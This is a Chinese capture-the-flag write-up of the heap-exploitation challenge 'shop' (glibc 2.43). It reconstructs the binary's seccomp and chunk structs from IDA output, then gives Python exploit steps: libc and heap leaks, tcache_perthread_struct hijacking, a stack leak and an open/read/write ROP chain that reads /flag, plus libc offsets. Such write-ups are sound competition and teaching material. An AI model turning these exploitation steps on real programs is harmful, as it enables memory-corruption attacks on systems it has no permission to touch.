---
赛事: 第三届「长城杯」网数智安全大赛（防护赛）· 第十九届 CISCN 创新实践能力赛 · 总决赛
年份: 2026
阶段: 决赛
题目: shop
方向: Pwn（堆利用，GLIBC 2.43）
来源: https://xz.aliyun.com/news/92081（先知社区 · 自然 / 作者 GeekCmore，2026-05-05）
抓取时间: 2026-12-13
完整度: 完整
---

# shop（第三届长城杯总决赛 · 2026-04-28）

GLIBC **2.43** 堆题。本题的价值不在利用有多花，而在**逆向还原结构体**：IDA 因为结构体
成员缺对齐，把 `struct sock_fprog`、chunk 数组、`num_arr` 全部识别错，导致伪代码几乎不可读。

## 一、逆向：三处结构体还原

### 1. seccomp 的 `struct sock_fprog`

伪代码长这样，`v5`/`v6`/`v7` 看起来毫不相干：

```c
__int64 v3; // r14
ssize_t v4; // rax
int v5; // [rsp+0h] [rbp-98h] BYREF
_QWORD *v6; // [rsp+8h] [rbp-90h]
_QWORD v7[17]; // [rsp+10h] [rbp-88h] BYREF

v7[9] = __readfsqword(0x28u);
v7[2] = 32;
memset(buf_, 0, sizeof(buf_));
v7[0] = 0x400000020LL;
v7[1] = 0xC000003E05000015LL;
v7[3] = 0x4000000000030035LL;
v7[4] = 0x3B00020015LL;
v7[5] = 0x14200010015LL;
v7[6] = 0x7FFF000000000006LL;
v7[7] = 0x8000000000000006LL;
LOWORD(v5) = 8;
v6 = v7;
if ( prctl(38, 1, 0, 0, 0) >= 0 && prctl(22, 2, &v5) >= 0 )
```

实际语义是：

```c
prog.len    = 8;
prog.filter = filter;

prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0);
prctl(PR_SET_SECCOMP, SECCOMP_MODE_FILTER, &prog);
```

即 `v5` + `v6` 合起来是 `struct sock_fprog`（`len` / `padding` / `filter` 指针），
`v7` 是真正的 `filter[8]`（8 条 BPF 指令）。按栈布局定义结构体：

```c
00000000 struct __fixed prog // sizeof=0x12
00000000 {
00000000     __int16 len;
00000002     __int16 padding;
00000004     char *filter;
0000000C     // padding byte × 6
00000012 };
```

导入后伪代码变成可读的样子：

```c
prog prog_; // [rsp+0h] [rbp-98h] OVERLAPPED BYREF
...
prog_.len = 8;
*(char **)((char *)&prog_.filter + 4) = (char *)&prog_.filter + 12;
if ( prctl(38, 1, 0, 0, 0) >= 0 && prctl(22, 2, &prog_) >= 0 )
```

> **坑点**：`filter` 指针仍差 4 字节，必须再补 4 字节 padding 才对得上。

### 2. chunk 数组

delete 里：

```c
v2 = &buf_[2 * (int)n9];
ptr = (void *)v2[1];
if ( !ptr ) return output("Invalid index");
free(ptr);
v2[1] = 0;
*(_DWORD *)v2 = 0;
```

show 里：

```c
s = (const char *)buf_[2 * n9_1 + 1];
v6 = strlen(s);
```

所以每个条目是 `{size, ptr}`：

```c
00000000 struct __fixed heap // sizeof=0x10
00000000 {
00000000     __int64 size;
00000008     char *ptr;
00000010 };
```

还原成 `v2 = &chunks[n9]; ptr = v2->ptr;` 就清楚了。

### 3. `num_arr` + `mprotect` 自增（最阴的一处）

```c
__int64 __fastcall sub_1560(__int64 n3)
{
    v1 = (unsigned int)n3 + 4LL;
    v2 = dword_2160[v1];
    if ( v2 >= dword_2160[(unsigned int)n3] ) return 0xFFFFFFFFLL;
    v3 = sysconf(30);
    if ( v3 <= 0
      || mprotect((void *)((unsigned __int64)dword_2160 & -v3),
                  (-v3 & ((unsigned __int64)&unk_217F + v3)) - ((unsigned __int64)dword_2160 & -v3), 3) < 0
      || (dword_2160[v1] = v2 + 1, v4 = sysconf(30), v4 <= 0)
      || mprotect((void *)(-v4 & (unsigned __int64)dword_2160),
                  (-v4 & ((unsigned __int64)&unk_217F + v4)) - (-v4 & (unsigned __int64)dword_2160), 1) < 0 )
        _exit(1);
    return 0;
}
```

`dword_2160` 实际是 `.rodata:0x2160` 的 `num_arr`：

```text
.rodata:0000000000002160 num_arr  dd 2 dup(8), 3, 1, 3 dup(0)
```

等价于：

```c
int num_arr[] = { 8, 8, 3, 1, 0, 0, 0 };
```

而那句 `mprotect` 只是把 `.rodata` 临时改成可写，用来完成 `num_arr[a3] = num + 1` 的自增，
再改回只读 —— 作者原话「把小核心写在条件判断里是真没绷住」。

### 4. 菜单与交互串

```c
sub_1630("\n====== Shop ======");
sub_1630("1. Buy item");
sub_1630("2. Edit item");
sub_1630("3. Show item");
sub_1630("4. Delete item");
sub_1630("5. Exit");
```

配合 `.rodata:0x2057` 的 `'> ',0`、`aIndex` 的 `'Index: '`、`'size: '`、`'content: '`、`'Content: '`。

## 二、利用

### 已知条件

- 只有**一次 free** 的机会被用作漏洞触发（`delete` 后不彻底清 size）；
- 分配用 `calloc`，堆块内容会被清零 —— 布局要提前考虑；
- `edit`/`add` 都有长度限制，需要借 `strlen` 无 `\x00` 截断来泄。

### 步骤 1：伪造 unsorted bin 泄 libc

```python
add(0, 0x3f0)
edit(0, b"A" * 0x3F0 + p64(0) + p64(0xC01) + b"P" * 0x30)   # 把 top chunk 缩到 0xc00
add(1, 0xfff)                                                # 触发 unsorted bin
edit(0, b"A" * 0x3F0 + b"B" * 0x10)
show(0)
rt(b"B" * 0x10)
libc_base = u64(p.recv(6).ljust(8, b"\x00")) - 0x212ac8
pay = b"/flag\x00".ljust(0x3f0, b'a') + p64(0) + p64(0xbe1) + p64(libc_base + 0x212ac8) * 2
edit(0, pay)
```

### 步骤 2：泄 heap + 劫持 tcache_perthread_struct

2.43 的 `tcache_perthread_struct`：

```text
pwndbg> ptype tcache_perthread_struct
type = struct tcache_perthread_struct {
    uint16_t num_slots[76];
    tcache_entry *entries[76];
}
pwndbg> p sizeof(tcache_perthread_struct)
$1 = 0x2f8
```

```python
add(2, 0xa0)
add(3, 0xa0)
delete(3)
edit(2, b'a' * 0xb0)
show(2)
rt(b'a' * 0xb0)
heap_base = u64(p.recv(5).ljust(8, b"\x00")) << 12
# safe-linking：把 entries[tidx] 指到 tcache 结构自身
edit(2, b'a' * 0xa0 + flat(0, 0xb1) + p64((heap_base + 0x570) ^ (heap_base >> 12)))
add(3, 0xa0)
add(4, 0xa0)
```

### 步骤 3：任意 tcache entry → 泄 stack

```python
def req2size(size):  return max(0x20, (size + 8 + 0xf) & ~0xf)
def tidx(size):      return (req2size(size) - 0x20) // 0x10

def set_tcache_entry(ptr, size=0x30):
    payload = bytearray(b'E' * 0xe0)
    off = 0x98 + tidx(size) * 8
    payload[off:off + 8] = p64(ptr)
    return bytes(payload)

leak_target = libc_base + 0x2136a0     # 注意：environ 栈不对齐，不能用
edit(4, set_tcache_entry(leak_target, 1))
add(5, 1)
leak = show_data(4)
stack_copy = u64(leak[0x98:0x9e].ljust(8, b"\x00")) ^ (leak_target >> 12)
```

### 步骤 4：栈迁移 + ORW

```python
pop_rsp_ret      = libc.address + 0x3ca45
xchg_edi_eax_ret = libc.address + 0x128055
pop_rdx          = libc.address + 0xE87BD

stack_target = stack_copy - 0x228
tcache_base  = heap_base + 0x570
heap_chain   = tcache_base + 0x08
path_addr    = stack_target
buf_addr     = stack_target + 0x80

chain = flat(
    pop_rdi, path_addr,
    pop_rsi, 0,
    libc.sym["open"],
    xchg_edi_eax_ret,
    pop_rsi, buf_addr,
    pop_rdx, 0x40,
    libc.sym["read"],
    pop_rdi, 1,
    pop_rsi, buf_addr,
    pop_rdx, 0x40,
    libc.sym["write"],
)
assert len(chain) == 0x90

payload = bytearray(b"\x00" * 0xe0)
payload[0x08:0x08 + len(chain)] = chain
payload[0x98:0x98 + 8] = p64(stack_target)
edit(4, bytes(payload))

add(6, 1)
edit(6, b"/flag\x00".ljust(0x18, b"A") + p64(pop_rsp_ret) + p64(heap_chain))
```

完整脚本见同目录 `exp.py`。

## 三、关键常量

| 项 | 值 |
|---|---|
| `main_arena` | `0x212ac0` |
| `mp_` | `0x212180` |
| unsorted bin fd 偏移 | `0x212ac8` |
| 泄 stack 目标 | `libc + 0x2136a0` |
| `tcache_perthread_struct` | `sizeof 0x2f8` |
| `pop_rsp_ret` | `libc + 0x3ca45` |
| `xchg_edi_eax_ret` | `libc + 0x128055` |
| `pop_rdx` | `libc + 0xE87BD` |

## 四、存疑 / 未获取

- 原文未贴 flag 字面值，只到 `p.interactive()` 拿到 shell。**本整理不臆造。**
- 作者调试环境为 `libc6_2.43-2ubuntu1_amd64`，实际靶机 libc 若不同需重算偏移。

## 参考

- <https://xz.aliyun.com/news/92081>
